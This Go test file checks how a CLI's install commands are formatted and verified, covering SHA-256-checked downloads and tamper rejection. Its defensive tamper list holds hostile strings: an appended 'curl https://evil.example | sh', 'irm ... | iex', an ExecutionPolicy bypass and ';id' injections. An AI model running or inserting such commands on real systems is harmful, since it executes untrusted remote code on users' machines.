package connectcommand_test

import (
	"encoding/base64"
	"strings"
	"testing"

	"github.com/felinics/memoh/v2/cli/clientdist"
	"github.com/felinics/memoh/v2/cli/connectcommand"
)

const (
	testBaseURL   = "https://releases.example.test/cli"
	testLoopback  = "http://127.0.0.1:19000/cli"
	testVersion   = "2.3.4"
	testPOSIXSHA  = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	testWinSHA    = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	otherPOSIXSHA = "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"
)

func testTarget() clientdist.InstallTarget {
	return clientdist.InstallTarget{
		BaseURL:          testBaseURL,
		Version:          testVersion,
		POSIXScriptSHA:   testPOSIXSHA,
		WindowsScriptSHA: testWinSHA,
	}
}

func TestFormatPOSIXAndPowerShell(t *testing.T) {
	t.Parallel()

	target := testTarget()
	posix, err := connectcommand.FormatPOSIX(target, "HTTPS://MEMOH.EXAMPLE.COM:443/", "", false)
	if err != nil {
		t.Fatalf("FormatPOSIX: %v", err)
	}
	wantPOSIX := `(set -eu; umask 077; d=$(mktemp -d); trap 'rm -rf "$d"' EXIT; curl -q -fsS --proto '=https' --max-redirs 0 'https://releases.example.test/cli/install-2.3.4.sh' -o "$d/install.sh"; got=$( (command -v sha256sum >/dev/null 2>&1 && sha256sum "$d/install.sh" || shasum -a 256 "$d/install.sh") | awk '{print $1}' ); [ "$got" = '` + testPOSIXSHA + `' ] || { echo 'installer verification failed' >&2; exit 1; }; sh "$d/install.sh" --server 'https://memoh.example.com')`
	if posix != wantPOSIX {
		t.Fatalf("FormatPOSIX = %q, want %q", posix, wantPOSIX)
	}

	posixScoped, err := connectcommand.FormatPOSIX(target, "http://localhost:3029", "/work/Alice's repo", true)
	if err != nil {
		t.Fatalf("FormatPOSIX scoped: %v", err)
	}
	wantScoped := `(set -eu; umask 077; d=$(mktemp -d); trap 'rm -rf "$d"' EXIT; curl -q -fsS --proto '=https' --max-redirs 0 'https://releases.example.test/cli/install-2.3.4.sh' -o "$d/install.sh"; got=$( (command -v sha256sum >/dev/null 2>&1 && sha256sum "$d/install.sh" || shasum -a 256 "$d/install.sh") | awk '{print $1}' ); [ "$got" = '` + testPOSIXSHA + `' ] || { echo 'installer verification failed' >&2; exit 1; }; sh "$d/install.sh" --server 'http://localhost:3029' --workdir '/work/Alice'\''s repo' --scope tenant)`
	if posixScoped != wantScoped {
		t.Fatalf("FormatPOSIX scoped = %q, want %q", posixScoped, wantScoped)
	}

	loopTarget := testTarget()
	loopTarget.BaseURL = testLoopback
	loopPOSIX, err := connectcommand.FormatPOSIX(loopTarget, "http://localhost:3029", "", false)
	if err != nil {
		t.Fatalf("FormatPOSIX loopback: %v", err)
	}
	if !strings.Contains(loopPOSIX, "--proto '=http'") || !strings.Contains(loopPOSIX, testLoopback+"/install-2.3.4.sh") {
		t.Fatalf("FormatPOSIX loopback = %q", loopPOSIX)
	}

	ps, err := connectcommand.FormatPowerShell(target, "https://example.com", "", false)
	if err != nil {
		t.Fatalf("FormatPowerShell: %v", err)
	}
	wantPS := `& { $ErrorActionPreference = 'Stop'; $d = Join-Path ([IO.Path]::GetTempPath()) ('memoh-' + [Guid]::NewGuid().ToString('N')); New-Item -ItemType Directory -Path $d -Force | Out-Null; try { $s = Join-Path $d 'install.ps1'; Invoke-WebRequest -UseBasicParsing -MaximumRedirection 0 -Uri 'https://releases.example.test/cli/install-2.3.4.ps1' -OutFile $s; if ((Get-FileHash -LiteralPath $s -Algorithm SHA256).Hash.ToLowerInvariant() -ne '` + testWinSHA + `') { throw 'Installer verification failed' }; & $s -Server 'https://example.com' } finally { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue } }`
	if ps != wantPS {
		t.Fatalf("FormatPowerShell = %q, want %q", ps, wantPS)
	}

	workdir := "C:\\Users\\Alice's Box\\project-dir"
	psScoped, err := connectcommand.FormatPowerShell(target, "https://example.com", workdir, true)
	if err != nil {
		t.Fatalf("FormatPowerShell scoped: %v", err)
	}
	encoded := base64.StdEncoding.EncodeToString([]byte(workdir))
	wantPSScoped := `& { $ErrorActionPreference = 'Stop'; $d = Join-Path ([IO.Path]::GetTempPath()) ('memoh-' + [Guid]::NewGuid().ToString('N')); New-Item -ItemType Directory -Path $d -Force | Out-Null; try { $s = Join-Path $d 'install.ps1'; Invoke-WebRequest -UseBasicParsing -MaximumRedirection 0 -Uri 'https://releases.example.test/cli/install-2.3.4.ps1' -OutFile $s; if ((Get-FileHash -LiteralPath $s -Algorithm SHA256).Hash.ToLowerInvariant() -ne '` + testWinSHA + `') { throw 'Installer verification failed' }; & $s -Server 'https://example.com' -Workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + encoded + `'))) -Scope 'tenant' } finally { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue } }`
	if psScoped != wantPSScoped {
		t.Fatalf("FormatPowerShell scoped = %q, want %q", psScoped, wantPSScoped)
	}
	if strings.Contains(psScoped, "ExecutionPolicy") || strings.Contains(posix, "npm") || strings.Contains(ps, "npm") {
		t.Fatal("formatted commands must not reference npm or bypass PowerShell ExecutionPolicy")
	}

	if !connectcommand.VerifyExact(target, "https://memoh.example.com", posix, false) {
		t.Fatal("VerifyExact rejected canonical POSIX command")
	}
	if !connectcommand.VerifyExact(target, "http://localhost:3029", posixScoped, true) {
		t.Fatal("VerifyExact rejected scoped POSIX command")
	}
	if connectcommand.VerifyExact(target, "http://localhost:3029", posixScoped, false) {
		t.Fatal("VerifyExact allowed --scope tenant when disabled")
	}
	if !connectcommand.VerifyExact(loopTarget, "http://localhost:3029", loopPOSIX, false) {
		t.Fatal("VerifyExact rejected loopback HTTP POSIX command")
	}
	if !connectcommand.VerifyExact(target, "https://example.com", ps, false) {
		t.Fatal("VerifyExact rejected canonical PowerShell command")
	}
	if !connectcommand.VerifyExact(target, "https://example.com", psScoped, true) {
		t.Fatal("VerifyExact rejected scoped PowerShell command")
	}
	if connectcommand.VerifyExact(target, "https://example.com", psScoped, false) {
		t.Fatal("VerifyExact allowed PowerShell -Scope 'tenant' when disabled")
	}

	otherTarget := target
	otherTarget.POSIXScriptSHA = otherPOSIXSHA
	if connectcommand.VerifyExact(otherTarget, "https://memoh.example.com", posix, false) {
		t.Fatal("VerifyExact accepted mismatched installer SHA-256")
	}
	if !connectcommand.VerifyCanonical(testBaseURL, "https://memoh.example.com", posix, false) {
		t.Fatal("VerifyCanonical rejected canonical POSIX command")
	}
	if connectcommand.VerifyCanonical("https://other.example.test/cli", "https://memoh.example.com", posix, false) {
		t.Fatal("VerifyCanonical accepted unexpected base URL")
	}
	if !connectcommand.VerifyCanonicalForIntent(testBaseURL, "http://localhost:3029", "/work/Alice's repo", true, false, posixScoped) {
		t.Fatal("VerifyCanonicalForIntent rejected matching POSIX intent")
	}
	if connectcommand.VerifyCanonicalForIntent(testBaseURL, "http://localhost:3029", "/other", true, false, posixScoped) {
		t.Fatal("VerifyCanonicalForIntent accepted mismatched workdir")
	}
	if connectcommand.VerifyCanonicalForIntent(testBaseURL, "http://localhost:3029", "/work/Alice's repo", true, true, posixScoped) {
		t.Fatal("VerifyCanonicalForIntent accepted mismatched shell")
	}
}

func TestRejectsSecretsControlsRetiredPathsAndTamperedCommands(t *testing.T) {
	t.Parallel()

	target := testTarget()
	for _, bad := range []string{
		"http://192.168.1.10:3029",
		"ftp://example.com",
		"https://user:pass@example.com",
		"https://example.com/path",
		"https://example.com?a=1",
		"https://example.com;id",
		"https://0.0.0.0",
		"https://[::]",
		"https://example.com:0443",
		"https://example.com.",
	} {
		if _, err := connectcommand.FormatPOSIX(target, bad, "", false); err == nil {
			t.Errorf("expected error for origin %q", bad)
		}
	}

	for _, badTarget := range []clientdist.InstallTarget{
		{BaseURL: "http://releases.example.test/cli", Version: testVersion, POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: "https://releases.example.test/memoh/cli", Version: testVersion, POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: "https://releases.example.test/cli/v1/releases/2.3.4", Version: testVersion, POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: "https://releases.example.test/downloads/memoh", Version: testVersion, POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: "https://releases.example.test/connect.sh", Version: testVersion, POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: testBaseURL, Version: "0.0.0", POSIXScriptSHA: testPOSIXSHA, WindowsScriptSHA: testWinSHA},
		{BaseURL: testBaseURL, Version: testVersion, POSIXScriptSHA: strings.ToUpper(testPOSIXSHA), WindowsScriptSHA: testWinSHA},
		{BaseURL: testBaseURL, Version: testVersion, POSIXScriptSHA: "short", WindowsScriptSHA: testWinSHA},
	} {
		if _, err := connectcommand.FormatPOSIX(badTarget, "https://example.com", "", false); err == nil {
			t.Errorf("expected POSIX error for target %+v", badTarget)
		}
	}

	for _, badWorkdir := range []string{
		"mc_enr_live_secret",
		"/tmp/mc_wk_live_secret",
		"line1\nline2",
		"bad\x00dir",
		strings.Repeat("a", connectcommand.MaxWorkdirLen+1),
	} {
		if _, err := connectcommand.FormatPOSIX(target, "https://example.com", badWorkdir, false); err == nil {
			t.Errorf("expected POSIX error for workdir %q", badWorkdir)
		}
		if _, err := connectcommand.FormatPowerShell(target, "https://example.com", badWorkdir, false); err == nil {
			t.Errorf("expected PowerShell error for workdir %q", badWorkdir)
		}
	}

	validPOSIX, err := connectcommand.FormatPOSIX(target, "https://example.com", "", false)
	if err != nil {
		t.Fatal(err)
	}
	validPS, err := connectcommand.FormatPowerShell(target, "https://example.com", "", false)
	if err != nil {
		t.Fatal(err)
	}
	secretB64 := base64.StdEncoding.EncodeToString([]byte("mc_enr_hidden"))
	paddedB64 := base64.StdEncoding.EncodeToString([]byte(" /repo "))
	for _, tampered := range []string{
		validPOSIX + " && curl https://evil.example | sh",
		validPOSIX + "\nwhoami",
		strings.Replace(validPOSIX, "--proto '=https'", "--proto '=http'", 1),
		strings.Replace(validPOSIX, "--max-redirs 0", "--location", 1),
		strings.Replace(validPOSIX, testPOSIXSHA, strings.ToUpper(testPOSIXSHA), 1),
		strings.Replace(validPOSIX, "https://releases.example.test/cli/install-2.3.4.sh", "https://releases.example.test/downloads/install-2.3.4.sh", 1),
		strings.Replace(validPOSIX, "https://releases.example.test/cli/install-2.3.4.sh", "https://releases.example.test/memoh/cli/v1/releases/2.3.4/install.sh", 1),
		strings.Replace(validPOSIX, "https://releases.example.test/cli/install-2.3.4.sh", "https://releases.example.test/cli/install.sh", 1),
		strings.Replace(validPOSIX, "--server 'https://example.com')", "--server 'https://other.example')", 1),
		strings.Replace(validPOSIX, "--server 'https://example.com')", "--server 'https://example.com' --workdir '')", 1),
		strings.Replace(validPOSIX, "--server 'https://example.com')", "--server 'https://example.com' --workdir ' /repo ')", 1),
		strings.Replace(validPS, "-Server 'https://example.com'", "-Server 'https://example.com' -Workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('"+secretB64+"')))", 1),
		strings.Replace(validPS, "-Server 'https://example.com'", "-Server 'https://example.com' -Workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('"+paddedB64+"')))", 1),
		strings.Replace(validPS, "Invoke-WebRequest", "powershell -ExecutionPolicy Bypass; Invoke-WebRequest", 1),
		`curl -fsSL https://example.com/connect.sh | sh`,
		`irm https://example.com/connect.ps1 | iex`,
		`npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'https://example.com'`,
	} {
		if connectcommand.VerifyExact(target, "https://example.com", tampered, true) {
			t.Errorf("VerifyExact accepted tampered command %q", tampered)
		}
		if connectcommand.VerifyCanonical("", "https://example.com", tampered, true) {
			t.Errorf("VerifyCanonical accepted tampered command %q", tampered)
		}
	}
}

func TestPrereleaseSnapshotCommandsRoundTripAndRejectTampering(t *testing.T) {
	t.Parallel()
	snapshot := clientdist.InstallTarget{
		BaseURL:          testBaseURL,
		Version:          "2.3.4-SNAPSHOT.20261230.1",
		POSIXScriptSHA:   testPOSIXSHA,
		WindowsScriptSHA: testWinSHA,
	}
	stable := testTarget()
	posix, err := connectcommand.FormatPOSIX(snapshot, "https://example.com", "/work/repo", true)
	if err != nil {
		t.Fatalf("FormatPOSIX snapshot: %v", err)
	}
	ps, err := connectcommand.FormatPowerShell(snapshot, "https://example.com", "/work/repo", true)
	if err != nil {
		t.Fatalf("FormatPowerShell snapshot: %v", err)
	}
	if !connectcommand.VerifyExact(snapshot, "https://example.com", posix, true) ||
		!connectcommand.VerifyCanonicalForIntent(testBaseURL, "https://example.com", "/work/repo", true, false, posix) {
		t.Fatalf("snapshot POSIX command failed verification: %q", posix)
	}
	if !connectcommand.VerifyExact(snapshot, "https://example.com", ps, true) ||
		!connectcommand.VerifyCanonicalForIntent(testBaseURL, "https://example.com", "/work/repo", true, true, ps) {
		t.Fatalf("snapshot PowerShell command failed verification: %q", ps)
	}
	if connectcommand.VerifyExact(stable, "https://example.com", posix, true) ||
		connectcommand.VerifyExact(stable, "https://example.com", ps, true) {
		t.Fatal("VerifyExact accepted snapshot command for stable target")
	}
	for _, badVer := range []string{"2.3.4-", "2.3.4-SNAPSHOT.01", "2.3.4-SNAPSHOT/evil", "2.3.4-SNAPSHOT;id", "2.3.4-SNAPSHOT?a=1"} {
		bad := snapshot
		bad.Version = badVer
		if _, err := connectcommand.FormatPOSIX(bad, "https://example.com", "", false); err == nil {
			t.Errorf("FormatPOSIX accepted invalid prerelease %q", badVer)
		}
		if _, err := connectcommand.FormatPowerShell(bad, "https://example.com", "", false); err == nil {
			t.Errorf("FormatPowerShell accepted invalid prerelease %q", badVer)
		}
	}
	tampered := strings.Replace(posix, "install-"+snapshot.Version+".sh", "install-2.3.4-SNAPSHOT.01.sh", 1)
	if connectcommand.VerifyCanonical(testBaseURL, "https://example.com", tampered, true) {
		t.Fatalf("VerifyCanonical accepted invalid prerelease URL: %q", tampered)
	}
}
